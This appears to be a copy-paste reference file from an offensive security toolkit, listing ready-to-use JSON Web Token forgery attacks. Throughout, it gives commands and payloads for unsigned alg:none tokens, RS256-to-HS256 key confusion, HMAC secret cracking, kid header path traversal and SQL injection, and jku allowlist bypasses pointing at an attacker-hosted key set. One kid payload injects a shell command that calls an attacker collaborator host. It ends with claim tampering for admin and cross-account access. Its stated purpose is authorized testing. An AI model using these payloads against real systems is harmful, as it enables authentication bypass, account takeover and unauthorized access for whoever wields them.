# JWT Payload Arsenal — `godmode-jwt`

Copy-paste JWT forgery/attack set. Authorized testing only. `SKILL.md` carries the curated subset and methodology; this file is the long tail. Pick by observed `alg`, header surface, and verifier behaviour. Every block notes when/why it works.

Legend: `$JWT` = captured token; `public.pem` = target's RSA/EC public key; `oast` = your collaborator host. base64url everywhere (`-_` not `+/`; strip `=` padding).

---

## 1. Decode / recon one-liners

```bash
# Full auto-scan (decode + flag alg:none/confusion/weak-secret candidates)
python3 jwt_tool.py "$JWT"
python3 jwt_tool.py "$JWT" -M at            # all-tests scan against a live endpoint (set -t target)

# Manual decode (add base64url padding)
pad(){ printf '%s' "$1========" | cut -c1-$(( (${#1}+3)/4*4 )); }
echo "$JWT" | cut -d. -f1 | tr '_-' '/+' | base64 -d 2>/dev/null; echo   # header
echo "$JWT" | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null; echo   # payload

# Pull the verifier's public key material
curl -s https://target/.well-known/jwks.json | jq .
curl -s https://target/.well-known/openid-configuration | jq .jwks_uri
```

Header fields to triage (each is a door): `alg`, `kid`, `jku`, `x5u`, `jwk`, `x5c`, `crit`, `typ`, `cty`, `enc`/`zip` (JWE).

---

## 2. Baseline verifier probes (decide everything cheaply)

```text
# P1  tamper one payload byte, KEEP original signature  -> accepted = verification effectively off (CRITICAL)
# P2  alg -> none / None / NONE / nOnE / "no"  + empty sig (keep trailing dot)
# P3  strip signature entirely (header.payload. )        -> some libs treat missing sig as valid
# P4  swap alg family (RS256->HS256) and resign with public key as HMAC key
# P5  duplicate claims {"sub":"you","sub":"admin"}        -> JSON parser last-key-wins differential
# P6  nested/empty header {"alg":""}, {"alg":null}        -> type-confusion in alg dispatch
```

## 3. `alg:none` family (unsigned acceptance)

```text
# Header JSON variants (base64url each, then append  .<payload>.  with EMPTY third segment)
{"alg":"none","typ":"JWT"}
{"alg":"None","typ":"JWT"}       {"alg":"NONE","typ":"JWT"}       {"alg":"nOnE","typ":"JWT"}
{"alg":"none"}                    {"typ":"JWT","alg":"none"}        # reorder to dodge naive string match
# Full token shape (note the trailing dot, empty signature):
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.<payload_b64url>.
```

```bash
python3 jwt_tool.py "$JWT" -X a           # emits none/None/NONE/nOnE automatically
```

Some libs reject empty sig but accept a garbage sig under `alg:none` — also try a non-empty third segment.

## 4. Algorithm confusion RS256/ES256 -> HS256 (public key as HMAC secret)

```bash
# A. Get the public key
#  - JWKS n,e -> PEM:
python3 -c "import jwt,base64,json; ..."   # or use jwt_tool's jwks->pem, or:
docker run --rm -it ticarpi/jwt_tool "$JWT" -V        # verify/derive
#  - No JWKS? derive candidate RSA moduli from TWO valid RS* tokens (jwt_tool cannot do this):
docker run --rm -it portswigger/sig2n "$JWT1" "$JWT2"   # PortSwigger wrapper of silentsignal/rsa_sign2n
#    -> prints candidate n values, X.509 + PKCS1 keys (base64) and a test token per candidate;
#       send each test token: the one the server accepts identifies the real key.

# B. Sign a tampered token with the public key as the HMAC secret
python3 jwt_tool.py "$JWT" -X k -pk public.pem                       # key-confusion token
python3 jwt_tool.py "$JWT" -X k -pk public.pem -I -pc role -pv admin  # same, with a tampered claim
```

Burp **JWT Editor**: New Symmetric Key -> paste base64 of the EXACT public-key bytes -> change `alg` to HS256 -> edit claims -> Sign. Byte-exactness matters: try PEM with and without trailing `\n`, and DER. Also try HS384/HS512 if HS256 is rejected.

## 5. Weak HMAC secret cracking (HS256/384/512) — zero target traffic

```bash
python3 jwt_tool.py "$JWT" -C -d wordlist.txt            # jwt_tool dictionary
hashcat -a 0 -m 16500 jwt.txt rockyou.txt                # wordlist
hashcat -a 0 -m 16500 jwt.txt rockyou.txt -r best64.rule # + rules
hashcat -a 3 -m 16500 jwt.txt '?a?a?a?a?a?a'             # brute short secrets
john jwt.txt --wordlist=rockyou.txt --format=HMAC-SHA256
# Then forge with the recovered secret:
python3 jwt_tool.py "$JWT" -T -S hs256 -p 'recovered_secret'
```

Try framework/default secrets first: `secret`, `secretkey`, `your-256-bit-secret`, `changeme`, `jwt_secret`, `supersecret`, the app/vendor name, `null`, empty string. Many starter templates ship these.

## 6. `kid` header injection (control which key verifies)

```text
# Path traversal -> point at predictable-content file; sign HS with that file's bytes
{"alg":"HS256","kid":"../../../../../../dev/null"}          # key = "" -> sign HS256 with EMPTY secret
{"alg":"HS256","kid":"/dev/null"}
{"alg":"HS256","kid":"../../../../proc/sys/kernel/randomize_va_space"}  # content "0"/"1" or "2"
{"alg":"HS256","kid":"file:///dev/null"}
{"alg":"HS256","kid":"../../../../../../etc/hostname"}      # if readable+guessable

# SQLi in kid -> make the key lookup return an attacker-known value
{"alg":"HS256","kid":"x' UNION SELECT 'attackerkey'-- -"}   # then sign HS256 with 'attackerkey'
{"alg":"HS256","kid":"x' UNION SELECT 0x61-- -"}

# OS command injection (rare; kid shelled out)
{"alg":"HS256","kid":"key.pem; curl http://oast/`id`"}

# SSRF via kid used as a URL
{"alg":"HS256","kid":"http://oast/key"}
```

`/dev/null` -> empty-key is the top variant (CVE-2026-44699-class: when a JWK/key has no `alg`, HMAC runs with a zero-length key).

## 7. `jku` / `x5u` header SSRF -> attacker JWKS

```text
# Host your JWKS (public key you hold the private for), point header at it, sign with your private key:
{"alg":"RS256","kid":"atk-1","jku":"https://oast/jwks.json"}
{"alg":"RS256","x5u":"https://oast/cert.pem"}
```
jku allowlist bypasses (parser vs fetcher differential):
```text
jku=https://trusted.example.com@oast/jwks.json           # userinfo
jku=https://oast/jwks.json#@trusted.example.com          # fragment
jku=https://trusted.example.com.oast/jwks.json           # suffix-match flaw
jku=https://trusted.example.com%2f..%2f@oast/jwks.json   # encoded path
jku=https://oast/\.trusted.example.com/jwks.json         # backslash normalization
# or chain an in-scope open redirect / SSRF on the trusted host to reach your JWKS
```
```bash
python3 jwt_tool.py "$JWT" -X s -ju https://oast/jwks.json   # jku spoof (you host the JWKS it writes)
```

## 8. `jwk` / `x5c` self-signed key injection (header-embedded key trusted)

```bash
python3 jwt_tool.py "$JWT" -X i          # inject self-generated jwk into header + resign
```
```text
# Manual: generate keypair, embed your public jwk in the header, sign with your private key
{"alg":"RS256","jwk":{"kty":"RSA","n":"<your_n>","e":"AQAB"},"kid":"atk"}
# x5c: embed your self-signed cert chain; verifiers that trust x5c without a CA check accept it
```

## 9. Algorithm-specific crypto bugs

```text
# ES256/384/512 "psychic signature" (CVE-2022-21449, Java 15-18): signature (r=0,s=0)
#   -> a zeroed ECDSA signature validates. Send r=0,s=0 (base64url of 64/96/132 zero bytes).
# Null/empty sig on asymmetric verifiers: header.payload.  (empty) against RS*/ES* — broken libs skip the check.
# jwt_tool: -X p emits the psychic-signature token; -X n a null signature; -X b a blank-password HMAC.
# Tervoort, BH USA 2023 ("Three New Attacks Against JSON Web Tokens"):
#  1. Sign/encrypt confusion: the app expects an RS*-signed JWS but the library also accepts JWE.
#     Encrypt your own claims to the server's RSA PUBLIC key (RSA-OAEP + A128GCM etc.); the library
#     decrypts with the private key and treats the result as authentic. Public key from JWKS or sig2n.
#     Affected per the whitepaper: Authlib < 1.1.0, JWCrypto < 1.4, lestrrat-go/jwx < 0.12.0 (check each advisory).
#  2. Polyglot token: python-jwt < 3.3.4 (CVE-2022-39227) parsed the compact form itself but let jwcrypto
#     verify, which also accepts JSON serialization -> signed payload != payload the app reads.
#     Shape: a JSON-serialized JWS carrying the original protected/payload/signature members, plus a
#     member whose NAME is a compact-looking "<header>.<forged-payload>." string that the naive splitter reads.
#  3. "Billion hashes" DoS: JWE PBES2 (alg PBES2-HS256+A128KW...) with header "p2c":2147483647 forces
#     PBKDF2 to run that many iterations before the tag check fails. jose (npm) CVE-2022-36083, jose-jwt < 4.1.
#     PROOF: one token with a modest p2c (e.g. 1e6) and a timing delta; never send the 2^31 value to prod.
```

## 10. Claim tampering targets (after you control the signature)

```text
# Privilege escalation
"role":"admin"   "is_admin":true   "isAdmin":true   "admin":1   "scope":"admin"   "groups":["admins"]
"permissions":["*"]   "authorities":["ROLE_ADMIN"]   "tier":"enterprise"   "plan":"pro"
# Identity swap (cross-account access)
"sub":"<victim-id>"   "user_id":1   "email":"victim@example.com"   "uid":"0"   "username":"admin"
# Tenant / multi-tenancy
"tenant":"other-org"   "org_id":"..."   "account":"..."
# Expiry / replay
"exp": <far future>   "nbf": 0   remove "exp"   reuse old token   check "jti" tracking
# OIDC specifics (see godmode-oauth): iss, aud==client_id, nonce match
```

## 11. jwt_tool recipe cheat sheet

```bash
python3 jwt_tool.py "$JWT"                          # decode + scan
python3 jwt_tool.py "$JWT" -T                       # interactive tamper
python3 jwt_tool.py "$JWT" -X a                     # alg:none variants
python3 jwt_tool.py "$JWT" -X k -pk public.pem      # RS256->HS256 confusion
python3 jwt_tool.py "$JWT" -X i                     # jwk injection
python3 jwt_tool.py "$JWT" -X s -ju https://oast/jwks.json   # jku spoof
python3 jwt_tool.py "$JWT" -C -d wordlist.txt       # crack HMAC secret
python3 jwt_tool.py "$JWT" -S hs256 -p 'secret'     # sign with known secret
python3 jwt_tool.py "$JWT" -S rs256 -pr priv.pem    # sign with your private key (jku/jwk)
python3 jwt_tool.py "$JWT" -Q jti                   # query a claim
# Live exploit mode (fires at a target — mind engagement noise):
python3 jwt_tool.py -t https://target/api -rh "Authorization: Bearer $JWT" -M at
```

## 12. Hashcat / crack modes

| Target | hashcat `-m` | Notes |
|---|---|---|
| JWT HS256/384/512 | `16500` | the whole `header.payload.signature` as the hash line |
| RSA/EC private key passphrase (PEM) | `22911`–`22931` | if you grab an encrypted key |

Crack extracted downstream hashes with `godmode` crypto tooling. Keep offline — zero target noise.
